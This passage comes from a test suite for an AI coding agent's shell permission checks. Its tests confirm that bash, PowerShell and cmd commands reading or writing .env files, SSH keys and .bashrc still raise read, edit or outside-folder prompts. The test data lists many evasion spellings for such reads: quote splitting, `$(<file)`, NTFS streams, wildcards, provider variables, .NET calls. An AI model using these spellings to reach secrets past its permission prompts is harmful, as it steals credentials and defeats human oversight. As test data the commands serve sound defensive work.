          const away = path.join(outside, "secret.txt").replaceAll("\\", "/")
          yield* Effect.promise(() => Bun.write(away, "secret"))
          const tmp = yield* tmpdirScoped({ git: true })
          yield* Effect.promise(() => Bun.write(path.join(tmp, ".env"), "KEY=1\n"))
          yield* runIn(
            tmp,
            Effect.gen(function* () {
              const err = new Error("prompt rejected")
              const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
              const stopAt = (permission: string) => ({
                ...ctx,
                ask: (req: Omit<PermissionV1.Request, "id" | "sessionID" | "tool">) =>
                  Effect.sync(() => {
                    requests.push(req)
                    if (req.permission === permission) throw err
                  }),
              })
              for (const command of ["cat 2>/dev/null .env", "true && cat < /dev/null .env", "echo | cat >&2 .env"]) {
                requests.length = 0
                const error = (yield* fail({ command }, stopAt("read"))).message
                expect({ command, error, read: requests.find((r) => r.permission === "read")?.patterns }).toEqual({
                  command,
                  error: err.message,
                  read: [".env"],
                })
              }
              requests.length = 0
              const command = `cat < /dev/null ${away}`
              expect((yield* fail({ command }, stopAt("external_directory"))).message).toBe(err.message)
              expect(requests[0]?.patterns).toEqual([glob(path.join(outside, "*"))])
              // A command's pattern holds the words bash passes it, so a rule for `cat *.env` sees `.env`.
              requests.length = 0
              yield* fail({ command: "true && cat 2>/dev/null .env" }, stopAt("bash"))
              expect(requests[0]?.patterns).toContain("cat 2>/dev/null .env")
              for (const command of ["cat <> notes.txt", "exec 3<>notes.txt"]) {
                requests.length = 0
                yield* fail({ command }, stopAt("edit"))
                expect({ command, edit: requests.find((r) => r.permission === "edit")?.patterns }).toEqual({
                  command,
                  edit: ["notes.txt"],
                })
              }
            }),
          )
        }),
      ),
    )
  }

  // bash removes quotes and escapes and expands wildcards before it opens a redirect's file, and `$(<file)` prints that
  // file without running any command, so a read written that way asks what `cat` of the same file asks: under read, and
  // for its folder when that lies outside the project.
  for (const item of shells.filter((item) => !PS.has(item.label) && item.label !== "cmd")) {
    it.live(`asks for the file a bash redirect or substitution reads, by the name bash opens [${item.label}]`, () =>
      withShell(
        item,
        Effect.gen(function* () {
          const outside = yield* tmpdirScoped()
          const away = path.join(outside, "secret.txt").replaceAll("\\", "/")
          const key = path.join(outside, ".ssh", "id_rsa").replaceAll("\\", "/")
          yield* Effect.promise(async () => {
            await Bun.write(away, "secret")
            await Bun.write(key, "secret")
          })
          const tmp = yield* tmpdirScoped({ git: true })
          yield* Effect.promise(async () => {
            await Bun.write(path.join(tmp, ".env"), "KEY=1\n")
            await Bun.write(path.join(tmp, "notes.txt"), "notes\n")
            await Bun.write(path.join(tmp, "id.pem"), "key\n")
          })
          yield* runIn(
            tmp,
            Effect.gen(function* () {
              const err = new Error("prompt rejected")
              const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
              const stopAt = (permission: string) => ({
                ...ctx,
                ask: (req: Omit<PermissionV1.Request, "id" | "sessionID" | "tool">) =>
                  Effect.sync(() => {
                    requests.push(req)
                    if (req.permission === permission) throw err
                  }),
              })
              for (const command of [
                'cd "$(<.e""nv)"',
                'cd "$(<.e\\nv)"',
                'cd "$(<.en?)"',
                "cd \"$(<$'.env')\"",
                "cd \"$(<$'\\x2eenv')\"",
                'cd "$(<.e"$UNSET_NAME"nv)"',
                "cd `<.env`",
                "cat .e''nv",
                "c''at .env",
              ]) {
                requests.length = 0
                const error = (yield* fail({ command }, stopAt("read"))).message
                const read = requests.find((r) => r.permission === "read")?.patterns ?? []
                expect({
                  command,
                  error,
                  env: read.includes(".env"),
                }).toEqual({
                  command,
                  error: err.message,
                  env: true,
                })
              }
              // Any file a redirect opens meets the read rules, by the name a wildcard matches.
              requests.length = 0
              yield* fail({ command: 'cd "$(<id.pe?)"' }, stopAt("read"))
              expect(requests.find((r) => r.permission === "read")?.patterns).toContain("id.pem")
              for (const [command, folder] of [
                [`cd "$(<${away})"`, outside],
                [`pushd "$(<${key})"`, path.join(outside, ".ssh")],
                [`git log "$(<${key})"`, path.join(outside, ".ssh")],
                [`while read l; do echo "$l"; done < ${away}`, outside],
              ] as const) {
                requests.length = 0
                const error = (yield* fail({ command }, stopAt("external_directory"))).message
                expect({
                  command,
                  error,
                  dirs: requests[0]?.patterns,
                }).toEqual({
                  command,
                  error: err.message,
                  dirs: [glob(path.join(folder, "*"))],
                })
              }
              // Past the outside-folder prompt, the read rules see the file too.
              const rules = Permission.fromConfig({
                read: { "*": "allow", "**/.ssh/*": "ask" },
              })
              requests.length = 0
              yield* fail({ command: `cd "$(<${key})"` }, stopAt("read"))
              expect(
                requests
                  .find((r) => r.permission === "read")
                  ?.patterns.some((p) => Permission.evaluate("read", p, rules).action === "ask"),
              ).toBe(true)
              // `$(<file)` runs no command, so it is asked for by itself, like a statement.
              requests.length = 0
              yield* fail({ command: 'git log "$(<notes.txt)"' }, stopAt("bash"))
              expect(requests.find((r) => r.permission === "bash")?.patterns).toContain("$(<notes.txt)")
              expect(requests.find((r) => r.permission === "bash")?.always).toEqual(['git log "$(<notes.txt)"'])
              // Reading a device opens no file.
              requests.length = 0
              yield* run({ command: "cat < /dev/null" }, stopAt("read"))
              expect(requests.map((r) => r.permission)).toEqual(["bash"])
              // bash's `*` takes in the key and does not match the leading dot of `.env`.
              requests.length = 0
              yield* fail({ command: "ls *" }, stopAt("read"))
              expect(requests.find((r) => r.permission === "read")?.patterns).toEqual(["id.pem"])
            }),
          )
        }),
      ),
    )
  }

  // PowerShell reads a file through a .NET call as easily as through a command, and refuses to parse `<` rather than
  // reading from it, so neither may slip past the read prompt the bash forms get.
  it.live("asks under read before PowerShell reads an environment file by command, redirect or .NET call", () =>
    Effect.gen(function* () {
      for (const item of yield* scanShells("pwsh")) {
        yield* withShell(
          item,
          Effect.gen(function* () {
            const tmp = yield* tmpdirScoped({ git: true })
            yield* runIn(
              tmp,
              Effect.gen(function* () {
                const err = new Error("read prompt rejected")
                const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                const rejectRead = {
                  ...ctx,
                  ask: (req: Omit<PermissionV1.Request, "id" | "sessionID" | "tool">) =>
                    Effect.sync(() => {
                      requests.push(req)
                      if (req.permission === "read") throw err
                    }),
                }
                for (const [command, file] of [
                  // PowerShell's built-in aliases for Get-Content.
                  ["cat .env", ".env"],
                  ["type .env", ".env"],
                  ["Get-Content -Path .env -Raw | Select-String KEY", ".env"],
                  ["gc '.env.local'", ".env.local"],
                  ['Get-Content "$PWD/.env"', ".env"],
                  // A name the scan cannot resolve is asked for as written.
                  ["Get-Content *.env", "*.env"],
                  ["while read line; do echo $line; done < .env.production", ".env.production"],
                  ['[IO.File]::ReadAllText(".env")', ".env"],
                  [
                    "$lines = [System.IO.File]::ReadAllLines('apps/web/.env.local')",
                    path.join("apps", "web", ".env.local"),
                  ],
                ] as const) {
                  requests.length = 0
                  const error = (yield* fail({ command }, rejectRead)).message
                  expect({
                    command,
                    error,
                    read: requests.find((r) => r.permission === "read")?.patterns,
                    edit: requests.find((r) => r.permission === "edit")?.patterns,
                  }).toEqual({ command, error: err.message, read: [file], edit: undefined })
                }
                // A .NET call is a statement of its own: checked and approved only as written.
                requests.length = 0
                const call = "[IO.File]::Delete('notes.txt')"
                yield* fail({ command: call }, capture(requests, err))
                expect(requests.map((r) => [r.permission, r.patterns, r.always])).toEqual([["bash", [call], [call]]])
                requests.length = 0
                yield* run({ command: "Get-Content .env.example; [IO.File]::ReadAllText('.envrc')" }, rejectRead)
                expect(requests.map((r) => r.permission)).not.toContain("read")
              }),
            )
          }),
        )
      }
    }),
  )

  // The PowerShell grammar parses no blank line, which is what the terminal tool has scanned for a terminal it opens with
  // no command. It runs nothing, so nothing is asked.
  it.live("asks nothing for a blank line in PowerShell", () =>
    Effect.gen(function* () {
      for (const item of yield* scanShells("pwsh"))
        for (const command of [" ", "\n"])
          yield* withShell(
            item,
            Effect.gen(function* () {
              const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
              yield* runIn(
                yield* tmpdirScoped(),
                run({ command }, { ...capture(requests), manual: () => Effect.succeed(true) }),
              )
              expect(requests).toEqual([])
            }),
          )
    }),
  )

  // Windows opens `.env` for `.ENV`, `.env ` and `.env.`, and a wildcard such as `.en?` opens whatever it matches, so
  // under PowerShell and cmd none of these may skip the read prompt that `.env` gets.
  it.live(
    "asks under read for the Windows spellings of an environment file and for wildcards that match one",
    () =>
      Effect.gen(function* () {
        const cases: Record<"pwsh" | "cmd", { asked: Array<[string, RegExp[]]>; quiet: string[] }> = {
          pwsh: {
            asked: [
              ["Get-Content .\\.ENV", [/^(\.\\)?\.env$/i]],
              ["Get-Content '.env '", [/^\.env$/]],
              ["Get-Content .env.", [/^\.env$/]],
              ["Get-Content .e`Nv", [/^\.env$/i]],
              ["[IO.File]::ReadAllText('.ENV.local')", [/^\.env\.local$/i]],
              ["Get-Content .e*", [/^\.env$/, /^\.env\.local$/]],
              ["Get-Content .en?", [/^\.env$/]],
              ["Get-Content *.ENV", [/^\*\.ENV$/]],
              ["switch -File .ENV { default { $_ } }", [/^\.env$/i]],
              ['Get-Content ".e$($null)nv"', [/^\.env$/]],
              ['Get-Content "$dir/.en?"', [/^\$dir\/\.env$/]],
              // NTFS streams: `::$DATA` is the file's own content, `:name` one of its alternate streams.
              ["Get-Content '.env::$DATA'", [/^\.env$/]],
              ["[IO.File]::ReadAllText('.env::$DATA')", [/^\.env$/]],
              ["Get-Content -LiteralPath .\\.env:stream", [/^(\.\\)?\.env$/]],
              ["Get-Content '.en?:stream:$DATA'", [/^\.env$/]],
              ["Get-Content ID_RSA", [/^id_rsa$/i]],
              ["Get-Content i`d_rsa", [/^id_rsa$/]],
              ["Get-Content server.pem.", [/^server\.pem$/]],
              ["Get-Content 'server.pem::$DATA'", [/^server\.pem$/]],
              ["Get-Content server.p?m", [/^server\.pem$/]],
              ['Get-Content "$dir/id_r?a"', [/^\$dir\/id_rsa$/]],
              ["Get-Content .ssh\\config", [/^\.ssh\\config$/]],
              ["[IO.File]::ReadAllText('id_rsa')", [/^id_rsa$/]],
            ],
            quiet: [
              "Get-Content *.txt",
              "Get-Content notes.txt",
              "Write-Output $x",
              "Get-Content .env.example",
              "Get-Content id_rsa.pub",
              "$h.GetEnumerator() | ForEach-Object { Write-Output $_.Key }",
              "Select-String credentials notes.txt",
            ],
          },
          cmd: {
            asked: [
              ["type .ENV", [/^\.env$/i]],
              ['type ".env "', [/^\.env$/]],
              ["type .env.", [/^\.env$/]],
              ["type .en?", [/^\.env$/]],
              ["type .e*", [/^\.env$/, /^\.env\.local$/]],
              ["type *.ENV", [/^\*\.ENV$/]],
              ["type .e%OS:~0,0%nv", [/^\.env$/]],
              ["type %CD%\\.en?", [/^%CD%\\\.env$/]],
              ["more < .env::$DATA", [/^\.env$/]],
              ["type .env:notes", [/^\.env$/]],
              ["type .e%OS:~0,0%nv:notes", [/^\.env$/]],
              ["type ID_RSA", [/^id_rsa$/i]],
              ["type i^d_rsa", [/^id_rsa$/]],
              ['type "id_rsa "', [/^id_rsa$/]],
              ["type server.pem:notes", [/^server\.pem$/]],
              ["type server.p?m", [/^server\.pem$/]],
              ["type %CD%\\id_r?a", [/^%CD%\\id_rsa$/]],
              // The programs that come with Git read a single quote and braces in cmd's line as bash does.
              ["cat .e'n'v", [/^\.env$/]],
              ["cat .e{n,}v", [/^\.env$/]],
              ["sh -c 'cat .env'", [/^\.env$/]],
              ["sh -c 'cat id_rsa & echo '", [/^id_rsa$/]],
            ],
            quiet: [
              "type *.txt",
              "dir *.log",
              "echo %PATH%",
              "type .env.example",
              "type id_rsa.pub",
              "findstr credentials notes.txt",
            ],
          },
        }
        for (const name of ["pwsh", "cmd"] as const) {
          for (const item of yield* scanShells(name)) {
            yield* withShell(
              item,
              Effect.gen(function* () {
                const tmp = yield* tmpdirScoped({ git: true })
                yield* Effect.promise(() =>
                  Promise.all([
                    Bun.write(path.join(tmp, ".env"), "KEY=1\n"),
                    Bun.write(path.join(tmp, ".env.local"), "KEY=2\n"),
                    Bun.write(path.join(tmp, "server.pem"), "text\n"),
                    Bun.write(path.join(tmp, "notes.txt"), "notes\n"),
                  ]),
                )
                yield* runIn(
                  tmp,
                  Effect.gen(function* () {
                    const err = new Error("read prompt rejected")
                    const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                    const rejectRead = {
                      ...ctx,
                      ask: (req: Omit<PermissionV1.Request, "id" | "sessionID" | "tool">) =>
                        Effect.sync(() => {
                          requests.push(req)
                          if (req.permission === "read") throw err
                        }),
                    }
                    for (const [command, files] of cases[name].asked) {
                      requests.length = 0
                      // A command that never finishes fails with its name, so a stalled Windows run says which one.
                      const error = (yield* awaitWithTimeout(
                        fail({ command }, rejectRead),
                        `${name} hung on ${command}`,
                        "20 seconds",
                      )).message
                      const read = requests.find((r) => r.permission === "read")?.patterns.toSorted()
                      expect({ command, error, read }).toEqual({
                        command,
                        error: err.message,
                        read: files.map((file) => expect.stringMatching(file)),
                      })
                    }
                    // The PowerShell grammar cannot parse an unquoted `$dir/.en?`, so the scan does not know what it reads:
                    // the whole command is approved only as written, behind the prefix no allow rule matches.
                    if (name === "pwsh") {
                      requests.length = 0
                      const command = "Get-Content $dir/.en?"
                      yield* awaitWithTimeout(run({ command }, rejectRead), `${name} hung on ${command}`, "20 seconds")
                      const bash = requests.find((r) => r.permission === "bash")
                      expect(bash?.patterns).toContain(UNREAD + command)
                      // Its `?` would stand for any character in a rule, so Allow always saves nothing for it.
                      expect(bash?.always).not.toContain(UNREAD + command)
                    }
                    for (const command of cases[name].quiet) {
                      requests.length = 0
                      yield* awaitWithTimeout(run({ command }, rejectRead), `${name} hung on ${command}`, "20 seconds")
                      expect({ command, permissions: requests.map((r) => r.permission) }).toEqual({
                        command,
                        permissions: ["bash"],
                      })
                    }
                  }),
                )
              }),
            )
          }
        }
      }),
    90_000,
  )

  // `${C:\x}` reads a file through the FileSystem provider and assigning to it writes the file, with no command in the
  // statement at all. Neither may run without the shell, read and edit prompts, under any agent.
  it.live("asks before a PowerShell provider variable reads or writes a file", () =>
    Effect.gen(function* () {
      for (const item of yield* scanShells("pwsh")) {
        yield* withShell(
          item,
          Effect.gen(function* () {
            const tmp = yield* tmpdirScoped({ git: true })
            const outside = yield* tmpdirScoped()
            yield* runIn(
              tmp,
              Effect.gen(function* () {
                const err = new Error("prompt rejected")
                const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                const stopAt = (permission: string) => ({
                  ...ctx,
                  ask: (req: Omit<PermissionV1.Request, "id" | "sessionID" | "tool">) =>
                    Effect.sync(() => {
                      requests.push(req)
                      if (req.permission === permission) throw err
                    }),
                })
                const cases: Array<{ command: string; bash: string[]; read?: RegExp; edit?: RegExp }> = [
                  { command: "${C:\\Users\\me\\proj\\.env}", bash: ["${C:\\Users\\me\\proj\\.env}"], read: /\.env$/ },
                  {
                    command: "$k = ${C:\\Users\\me\\.ssh\\id_rsa}; $k",
                    bash: ["$k = ${C:\\Users\\me\\.ssh\\id_rsa}", "$k"],
                    read: /id_rsa$/,
                  },
                  {
                    command: "${C:\\Users\\me\\.bashrc} = 'evil'",
                    bash: ["${C:\\Users\\me\\.bashrc} = 'evil'"],
                    edit: /\.bashrc$/,
                  },
                  {
                    command: "${C:\\Users\\me\\.bashrc} += 'evil'",
                    bash: ["${C:\\Users\\me\\.bashrc} += 'evil'"],
                    read: /\.bashrc$/,
                    edit: /\.bashrc$/,
                  },
                  {
                    command: "${Microsoft.PowerShell.Core\\FileSystem::C:\\Users\\me\\.ssh\\id_rsa}",
                    bash: ["${Microsoft.PowerShell.Core\\FileSystem::C:\\Users\\me\\.ssh\\id_rsa}"],
                    read: /id_rsa$/,
                  },
                  { command: "$c:id_rsa", bash: ["$c:id_rsa"], read: /id_rsa$/ },
                  {
                    command: 'Write-Output "${C:\\Users\\me\\.ssh\\id_rsa}"',
                    bash: ['Write-Output "${C:\\Users\\me\\.ssh\\id_rsa}"'],
                    read: /id_rsa$/,
                  },
                  { command: "foreach (${C:\\x} in 1) {}", bash: ["foreach (${C:\\x} in 1) {}"], edit: /x$/ },
                  {
                    command: "${function:git} = { Get-Date }; git status",
                    bash: ["${function:git} = { Get-Date }", "Get-Date", "git status"],
                    edit: /^function:git$/,
                  },
                ]
                for (const entry of cases) {
                  requests.length = 0
                  const error = (yield* fail({ command: entry.command }, stopAt(entry.read ? "read" : "bash"))).message
                  const bash = requests.find((r) => r.permission === "bash")
                  const read = requests.find((r) => r.permission === "read")?.patterns
                  const edit = requests.find((r) => r.permission === "edit")?.patterns
                  expect({ command: entry.command, error, bash: bash?.patterns.toSorted() }).toEqual({
                    command: entry.command,
                    error: err.message,
                    bash: entry.bash.toSorted(),
                  })
                  if (entry.read) expect(read).toEqual([expect.stringMatching(entry.read)])
                  else expect(read).toBeUndefined()
                  if (entry.edit) expect(edit).toEqual([expect.stringMatching(entry.edit)])
                  else expect(edit).toBeUndefined()
                }
                // A statement whose only command changes directory adds no shell pattern, but it still reads the
                // variable, and Set-Location prints the value it was given.
                for (const command of [
                  'cd "${C:\\Users\\me\\proj\\.env}"',
                  "cd ${C:\\Users\\me\\proj\\.env}",
                  'Set-Location -Path "${C:\\Users\\me\\proj\\.env}"',
                  "if (${C:\\Users\\me\\proj\\.env}) { cd x }",
                  "foreach ($l in ${C:\\Users\\me\\proj\\.env}) { cd $l }",
                ]) {
                  requests.length = 0
                  const error = (yield* fail({ command }, stopAt("read"))).message
                  const read = requests.find((r) => r.permission === "read")?.patterns
                  expect({ command, error, read }).toEqual({
                    command,
                    error: err.message,
                    read: [expect.stringMatching(/\.env$/)],
                  })
                }

                // The provider globs a variable's path and reads a stream by its file's name, so these read `.env`.
                yield* Effect.promise(() => Bun.write(path.join(tmp, ".env"), "KEY=1\n"))
                for (const command of [
                  `git log \${FileSystem::${tmp}/.en?}`,
                  `git log "\${FileSystem::${tmp}/.env::$DATA}"`,
                  'git log "${C:\\Users\\me\\proj\\.env::$DATA}"',
                ]) {
                  requests.length = 0
                  const error = (yield* fail({ command }, stopAt("read"))).message
                  const read = requests.find((r) => r.permission === "read")?.patterns ?? []
                  expect({ command, error, env: read.some((item) => /(^|[\\/])\.env$/.test(item)) }).toEqual({
                    command,
                    error: err.message,
                    env: true,
                  })
                }

                // A drive the scan cannot place may map any folder, so it asks as a folder outside the project does.
                requests.length = 0
                const temp = "git log ${Temp:\\x}"
                expect((yield* fail({ command: temp }, stopAt("external_directory"))).message).toBe(err.message)
                requests.length = 0
                yield* run({ command: "${function:git}" }, capture(requests))
                expect(requests.map((r) => r.permission)).not.toContain("external_directory")

                // A statement without a command is approved only as written.
                requests.length = 0
                yield* fail({ command: "${C:\\Users\\me\\proj\\.env}" }, stopAt("read"))
                expect(requests.find((r) => r.permission === "bash")?.always).toEqual(["${C:\\Users\\me\\proj\\.env}"])

                // A file outside the project asks for its folder, as the read and edit tools do.
                for (const command of [
                  `\${FileSystem::${outside}/notes.txt} = 'evil'`,
                  `sc ${outside}/notes.txt evil`,
                  `gi ${outside}/notes.txt`,
                  `Microsoft.PowerShell.Management\\Get-Content ${outside}/notes.txt`,
                  `Get-Content Microsoft.PowerShell.Core\\FileSystem::${outside}/notes.txt`,
                ]) {
                  requests.length = 0
                  expect((yield* fail({ command }, stopAt("external_directory"))).message).toBe(err.message)
                  expect({ command, dirs: requests[0]?.patterns }).toEqual({
                    command,
                    dirs: [glob(path.join(outside, "*"))],
                  })
                }

                // Environment, scoped and plain variables are not files.
                requests.length = 0
                yield* run(
                  { command: "$env:PATH; ${env:PATH}; $global:a = 1; $b = $a; $variable:b" },
                  capture(requests),
                )
                expect(requests.map((r) => r.permission)).toEqual(["bash"])
              }),
            )
          }),
        )
      }
    }),
  )

  // PowerShell's Copy-Item and Move-Item (`cp`, `mv`, `copy`, `cpi`, `move`, `mi`) and Tee-Object (`tee`), and cmd's copy
  // and move, write a file by name as cp, mv and tee do under bash (section 8.2). So the file each writes asks what the
  // edit tool asks, and the prompt guard sees a copy onto a global prompt file whatever the shell. Off Windows,
  // PowerShell's `cp`, `mv` and `tee` are the native tools.
  it.live("asks edit for the file a PowerShell or cmd copy, move or tee writes", () =>
    Effect.gen(function* () {
      for (const name of ["pwsh", "cmd"] as const) {
        for (const item of yield* scanShells(name)) {
          yield* withShell(
            item,
            Effect.gen(function* () {
              const tmp = yield* tmpdirScoped({ git: true })
              const outside = yield* tmpdirScoped()
              yield* Effect.promise(() => fs.mkdir(path.join(tmp, "out"), { recursive: true }))
              const away = path.join(outside, "vector.json")
              const relative = (file: string) => path.relative(tmp, file).replaceAll("\\", "/")
              yield* runIn(
                tmp,
                Effect.gen(function* () {
                  // Every ask up to the shell's own, which stops the command before it runs.
                  const asked = Effect.fnUntraced(function* (command: string) {
                    const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                    yield* fail(
                      { command },
                      {
                        ...ctx,
                        ask: (req: Omit<PermissionV1.Request, "id" | "sessionID" | "tool">) =>
                          Effect.sync(() => {
                            requests.push(req)
                            if (req.permission === "bash") throw new Error("stop before running")
                          }),
                      },
                    )
                    const edit = requests.find((r) => r.permission === "edit")?.patterns
                    return {
                      command,
                      edit: edit?.map((file) => file.replaceAll("\\", "/")),
                      dirs: requests.find((r) => r.permission === "external_directory")?.patterns ?? [],
                    }
                  })
                  const cases: Array<[string, string[] | undefined]> =
                    name === "pwsh"
                      ? [
                          ["cp a.txt b.txt", ["b.txt"]],
                          [`cp planted.json ${away}`, [relative(away)]],
                          [`Copy-Item -Destination ${away} -Path planted.json`, [relative(away)]],
                          // A named source leaves the first position to the destination.
                          ["Copy-Item -Path a.txt b.txt -Force", ["b.txt"]],
                          ["Copy-Item -LiteralPath:a.txt -Dest:b.txt -Recurse:$false", ["b.txt"]],
                          ["Move-Item a.txt b.txt -ErrorAction SilentlyContinue", ["b.txt"]],
                          ["move a.txt b.txt", ["b.txt"]],
                          ["mi -Path a.txt -Destination b.txt", ["b.txt"]],
                          // Into a folder, each source keeps its name.
                          ["Copy-Item a.txt,c.txt out", ["out/a.txt", "out/c.txt"]],
                          ["Get-Date | Tee-Object -FilePath log.txt", ["log.txt"]],
                          ["Get-Date | tee -Append log.txt", ["log.txt"]],
                          ["Get-Date | Tee-Object -Variable now", undefined],
                          // Without a destination the cmdlets copy or move into the current location.
                          ["Copy-Item a.txt", ["a.txt"]],
                          [`Copy-Item ${away}`, ["vector.json"]],
                          [`Move-Item -Path ${away}`, ["vector.json"]],
                          ...((process.platform === "win32"
                            ? [
                                // On Windows cp, mv and tee are the cmdlets' aliases.
                                ["mv a.txt b.txt -ErrorAction SilentlyContinue", ["b.txt"]],
                              ]
                            : [
                                // Elsewhere they run the native tools, which read their words as under bash.
                                ["cp -t out a.txt", ["out/a.txt"]],
                                [`cp -t ${outside} vector.json`, [relative(away)]],
                                ["mv a.txt c.txt out", ["out/a.txt", "out/c.txt"]],
                                ["Get-Date | tee one.log two.log", ["one.log", "two.log"]],
                                ["cp a.txt", undefined],
                              ]) satisfies Array<[string, string[] | undefined]>),
                        ]
                      : [
                          ["copy /Y a.txt b.txt", ["b.txt"]],
                          // A path that starts with a slash is a switch to cmd, so off Windows the file is reached
                          // relatively.
                          [
                            `copy planted.json ${process.platform === "win32" ? away : relative(away)}`,
                            [relative(away)],
                          ],
                          ["move a.txt out", ["out/a.txt"]],
                          // Without a destination copy writes into the current folder.
                          ["copy a.txt", ["a.txt"]],
                          [`copy /Y ${process.platform === "win32" ? away : relative(away)}`, ["vector.json"]],
                          ["move a.txt", undefined],
                        ]
                  for (const [command, edit] of cases)
                    expect(yield* asked(command)).toEqual({
                      command,
                      edit,
                      dirs: edit?.some((file) => file.endsWith("vector.json")) ? [glob(path.join(outside, "*"))] : [],
                    })
                }),
              )
            }),
          )
        }
      }
    }),
  )

  each("asks for edit permission for the files a redirect writes", () =>
    Effect.gen(function* () {
      const outside = yield* tmpdirScoped()
      yield* runIn(
        projectRoot,
        Effect.gen(function* () {
          const err = new Error("stop before running")
          const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
          const target = path.join(outside, "notes.txt").replaceAll("\\", "/")
          yield* fail(
            { command: `git status > zz-redirect.txt 2>&1 >> "${target}"` },
            {
              ...ctx,
              ask: (req) =>
                Effect.sync(() => {
                  requests.push(req)
                  if (req.permission === "bash") throw err
                }),
            },
          )
          const edit = requests.find((r) => r.permission === "edit")
          expect(edit?.patterns).toHaveLength(2)
          expect(edit?.patterns.some((item) => item.replaceAll("\\", "/").endsWith("engine/zz-redirect.txt"))).toBe(
            true,
          )
          expect(requests.find((r) => r.permission === "external_directory")?.patterns).toContain(
            glob(path.join(outside, "*")),
          )
          // Descriptor merges and the null device write no file.
          requests.length = 0
          yield* fail({ command: "git status 2>&1 > /dev/null" }, capture(requests, err))
          expect(requests.map((r) => r.permission)).toEqual(["bash"])
        }),
      )
    }),
  )

  each("asks for external_directory permission for wildcard external paths", () =>
    runIn(
      projectRoot,
      Effect.gen(function* () {
        const err = new Error("stop after permission")
        const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
        const file = process.platform === "win32" ? `${process.env.WINDIR!.replaceAll("\\", "/")}/*` : "/etc/*"
        const want = process.platform === "win32" ? glob(path.join(process.env.WINDIR!, "*")) : "/etc/*"
        expect(
          yield* fail(
            {
              command: `cat ${file}`,
            },
            capture(requests, err),
          ),
        ).toMatchObject({ message: err.message })
        const extDirReq = requests.find((r) => r.permission === "external_directory")
        expect(extDirReq).toBeDefined()
        expect(extDirReq!.patterns).toContain(want)
      }),
    ),
  )

  // git diff prints whole files once one of them lies outside the work tree, with or without --no-index.
  for (const item of shells.filter((item) => !PS.has(item.label) && item.label !== "cmd")) {
    it.live(`asks for external_directory permission for files git diff reads [${item.label}]`, () =>
      withShell(
        item,
        Effect.gen(function* () {
          const outside = yield* tmpdirScoped()
          const file = path.join(outside, "id_rsa").replaceAll("\\", "/")
          yield* Effect.promise(() => Bun.write(file, "secret"))
          const tmp = yield* tmpdirScoped({ git: true })
          yield* runIn(
            tmp,
            Effect.gen(function* () {
              const err = new Error("stop after permission")
              for (const [command, want] of [
                [`git diff /dev/null ${file}`, glob(path.join(outside, "*"))],
                [`git diff ${file} README.md`, glob(path.join(outside, "*"))],
                [`git diff --no-index -- README.md ${file}`, glob(path.join(outside, "*"))],
                // Git Bash says where Windows has it.
                ["git diff /dev/null .env", process.platform === "win32" ? "\\\\.\\NUL\\*" : "/dev/*"],
              ]) {
                const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                expect(yield* fail({ command }, capture(requests, err))).toMatchObject({ message: err.message })
                expect(requests.find((r) => r.permission === "external_directory")?.patterns).toContain(want)
              }
              // Revisions and paths inside the workspace ask only for the command.
              const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
              yield* fail({ command: "git diff main..HEAD -- src/index.ts HEAD~1" }, capture(requests, err))
              expect(requests.map((r) => r.permission)).toEqual(["bash"])
            }),
          )
        }),
      ),
    )
  }

  if (process.platform === "win32") {
    if (bash) {
      it.live("asks for nested bash command permissions [bash]", () =>
        withShell(
          { label: "bash", shell: bash },
          Effect.gen(function* () {
            const outerTmp = yield* tmpdirScoped()
            yield* Effect.promise(() => Bun.write(path.join(outerTmp, "outside.txt"), "x"))
            yield* runIn(
              projectRoot,
              Effect.gen(function* () {
                const file = path.join(outerTmp, "outside.txt").replaceAll("\\", "/")
                const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                yield* run(
                  {
                    command: `echo $(cat "${file}")`,
                  },
                  capture(requests),
                )
                const extDirReq = requests.find((r) => r.permission === "external_directory")
                const bashReq = requests.find((r) => r.permission === "bash")
                expect(extDirReq).toBeDefined()
                expect(extDirReq!.patterns).toContain(glob(path.join(outerTmp, "*")))
                expect(bashReq).toBeDefined()
                expect(bashReq!.patterns).toContain(`cat "${file}"`)
              }),
            )
          }),
        ),
      )
    }

    for (const item of ps) {
      it.live(`asks for external_directory permission for PowerShell paths after switches [${item.label}]`, () =>
        withShell(
          item,
          runIn(
            projectRoot,
            Effect.gen(function* () {
              const err = new Error("stop after permission")
              const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
              expect(
                yield* fail(
                  {
                    command: `Copy-Item -PassThru "${process.env.WINDIR!.replaceAll("\\", "/")}/win.ini" ./out`,
                  },
                  capture(requests, err),
                ),
              ).toMatchObject({ message: err.message })
              const extDirReq = requests.find((r) => r.permission === "external_directory")
              expect(extDirReq).toBeDefined()
              expect(extDirReq!.patterns).toContain(glob(path.join(process.env.WINDIR!, "*")))
            }),
          ),
        ),
      )
    }

    for (const item of ps) {
      it.live(`asks for nested PowerShell command permissions [${item.label}]`, () =>
        withShell(
          item,
          runIn(
            projectRoot,
            Effect.gen(function* () {
              const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
              const file = `${process.env.WINDIR!.replaceAll("\\", "/")}/win.ini`
              yield* run(
                {
                  command: `Write-Output $(Get-Content ${file})`,
                },
                capture(requests),
              )
              const extDirReq = requests.find((r) => r.permission === "external_directory")
              const bashReq = requests.find((r) => r.permission === "bash")
              expect(extDirReq).toBeDefined()
              expect(extDirReq!.patterns).toContain(glob(path.join(process.env.WINDIR!, "*")))
              expect(bashReq).toBeDefined()
              expect(bashReq!.patterns).toContain(`Get-Content ${file}`)
            }),
          ),
        ),
      )
    }

    for (const item of ps) {
      it.live(`asks for external_directory permission for drive-relative PowerShell paths [${item.label}]`, () =>
        withShell(
          item,
          Effect.gen(function* () {
            const tmp = yield* tmpdirScoped()
            yield* runIn(
              tmp,
              Effect.gen(function* () {
